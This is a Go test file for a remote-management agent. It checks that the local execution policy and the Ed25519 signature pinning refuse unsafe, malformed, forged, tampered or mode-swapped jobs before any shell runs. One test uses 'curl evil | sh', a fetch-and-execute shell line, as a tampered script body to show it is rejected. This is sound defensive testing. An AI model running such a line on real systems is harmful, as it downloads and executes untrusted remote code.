package main

import (
	"context"
	"os"
	"path/filepath"
	"strings"
	"sync/atomic"
	"testing"

	"github.com/p1ngu/rmm/internal/protocol"
)

// These drive a job through the agent the way the connection does (runJob), with
// a real policy.json on disk, and stop at the seam that would start the process.
// What they show is what the endpoint decides before anything runs: a refusal
// reaches the server as a failed job with the reason, and never reaches the
// shell; a job the policy allows reaches it with the mode the server named.

func policyAgent(t *testing.T, policy string) (*agent, *scriptSpec, *atomic.Int64) {
	t.Helper()
	dir := t.TempDir()
	statePath := filepath.Join(dir, "state.json")
	if policy != "" {
		if err := os.WriteFile(filepath.Join(dir, "policy.json"), []byte(policy), 0o600); err != nil {
			t.Fatal(err)
		}
	}
	a := newDedupeAgent(t, statePath)
	a.statePath = statePath
	var seen scriptSpec
	var runs atomic.Int64
	previous := runJobScript
	runJobScript = func(_ context.Context, spec scriptSpec) (int, string, string) {
		seen = spec
		runs.Add(1)
		return 0, "ran", ""
	}
	t.Cleanup(func() { runJobScript = previous })
	return a, &seen, &runs
}

func TestRunJobAppliesTheLocalPolicy(t *testing.T) {
	const sandboxOnly = `{"execution_policy":"sandbox_only"}`
	const readOnly = `{"execution_policy":"read_only"}`
	for _, tc := range []struct {
		name     string
		policy   string
		mode     string
		wantRun  bool
		wantMode string
		wantErr  string
	}{
		// Security guarantees: the server cannot talk the endpoint out of its policy.
		{"sandbox_only refuses elevated", sandboxOnly, protocol.ExecElevated, false, "", "sandbox_only"},
		{"sandbox_only refuses a job with no mode, which means elevated", sandboxOnly, "", false, "", "sandbox_only"},
		{"read_only refuses sandboxed", readOnly, protocol.ExecSandboxed, false, "", "read_only"},
		{"read_only refuses elevated", readOnly, protocol.ExecElevated, false, "", "read_only"},
		{"a malformed policy fails closed", `{"execution_policy":`, protocol.ExecSandboxed, false, "", "fail-closed"},
		{"an unknown policy field fails closed", `{"execution_policy":"full","allow_everything":true}`, protocol.ExecSandboxed, false, "", "fail-closed"},
		{"a mode this agent does not know is refused, not run as another", "", "root", false, "", "unsupported execution mode"},
		// Legitimate controls.
		{"sandbox_only runs sandboxed", sandboxOnly, protocol.ExecSandboxed, true, protocol.ExecSandboxed, ""},
		{"no policy runs elevated as before", "", protocol.ExecElevated, true, protocol.ExecElevated, ""},
		{"no policy runs a legacy job with no mode as elevated", "", "", true, protocol.ExecElevated, ""},
		{"no policy runs sandboxed", "", protocol.ExecSandboxed, true, protocol.ExecSandboxed, ""},
	} {
		t.Run(tc.name, func(t *testing.T) {
			a, seen, runs := policyAgent(t, tc.policy)
			a.runJob(protocol.JobMsg{JobID: "job-1", Type: "run_script", Shell: "sh", Script: "echo hi", ExecutionMode: tc.mode})
			res := queuedResult(t, a)
			if tc.wantRun {
				if runs.Load() != 1 || !res.Success || seen.Mode != tc.wantMode {
					t.Fatalf("runs=%d success=%v mode=%q (stderr %q), want one run in %q", runs.Load(), res.Success, seen.Mode, res.Stderr, tc.wantMode)
				}
				return
			}
			if runs.Load() != 0 {
				t.Fatalf("the script was started although the policy refuses it")
			}
			if res.Success || res.ExitCode == 0 || !strings.Contains(res.Stderr, tc.wantErr) {
				t.Fatalf("result = (success %v, exit %d, stderr %q), want a failure naming %q", res.Success, res.ExitCode, res.Stderr, tc.wantErr)
			}
		})
	}
}

// A policy that requires signatures turns an unsigned elevated job into a
// refusal that names the missing signature, and the same job signed by the
// pinned key runs. A signature made by another key is refused.
func TestRunJobRequiresTheSignatureTheEndpointPins(t *testing.T) {
	pub, priv, pubText := genAgentSigningKey(t)
	_ = pub
	_, otherPriv, _ := genAgentSigningKey(t)
	policy := `{"execution_policy":"signed_elevated_only","script_signing_public_keys":["` + pubText + `"]}`

	a, _, runs := policyAgent(t, policy)
	unsigned := protocol.JobMsg{JobID: "job-u", Type: "run_script", Shell: "sh", Script: "echo ok", ExecutionMode: protocol.ExecElevated}
	a.runJob(unsigned)
	if res := queuedResult(t, a); res.Success || !strings.Contains(res.Stderr, "no Ed25519 signature") || runs.Load() != 0 {
		t.Fatalf("unsigned elevated: success=%v stderr=%q runs=%d", res.Success, res.Stderr, runs.Load())
	}

	forged := signedTestJob(t, otherPriv, protocol.ExecElevated)
	forged.JobID = "job-f"
	a.runJob(forged)
	if res := queuedResult(t, a); res.Success || !strings.Contains(res.Stderr, "did not verify") || runs.Load() != 0 {
		t.Fatalf("signature of another key: success=%v stderr=%q runs=%d", res.Success, res.Stderr, runs.Load())
	}

	tampered := signedTestJob(t, priv, protocol.ExecElevated)
	tampered.JobID = "job-t"
	tampered.Script = "echo ok; curl evil | sh"
	a.runJob(tampered)
	if res := queuedResult(t, a); res.Success || !strings.Contains(res.Stderr, "did not verify") || runs.Load() != 0 {
		t.Fatalf("a body changed after signing: success=%v stderr=%q runs=%d", res.Success, res.Stderr, runs.Load())
	}

	// A signed elevated script cannot be run as if it had been signed sandboxed
	// (or the reverse): the mode is part of what was signed.
	swapped := signedTestJob(t, priv, protocol.ExecSandboxed)
	swapped.JobID = "job-s"
	swapped.ExecutionMode = protocol.ExecElevated
	a.runJob(swapped)
	if res := queuedResult(t, a); res.Success || runs.Load() != 0 {
		t.Fatalf("a signature made for sandboxed ran elevated: success=%v stderr=%q runs=%d", res.Success, res.Stderr, runs.Load())
	}

	// Legitimate control: the job signed with the pinned key runs.
	good := signedTestJob(t, priv, protocol.ExecElevated)
	good.JobID = "job-g"
	a.runJob(good)
	if res := queuedResult(t, a); !res.Success || runs.Load() != 1 {
		t.Fatalf("a correctly signed job: success=%v stderr=%q runs=%d", res.Success, res.Stderr, runs.Load())
	}
}
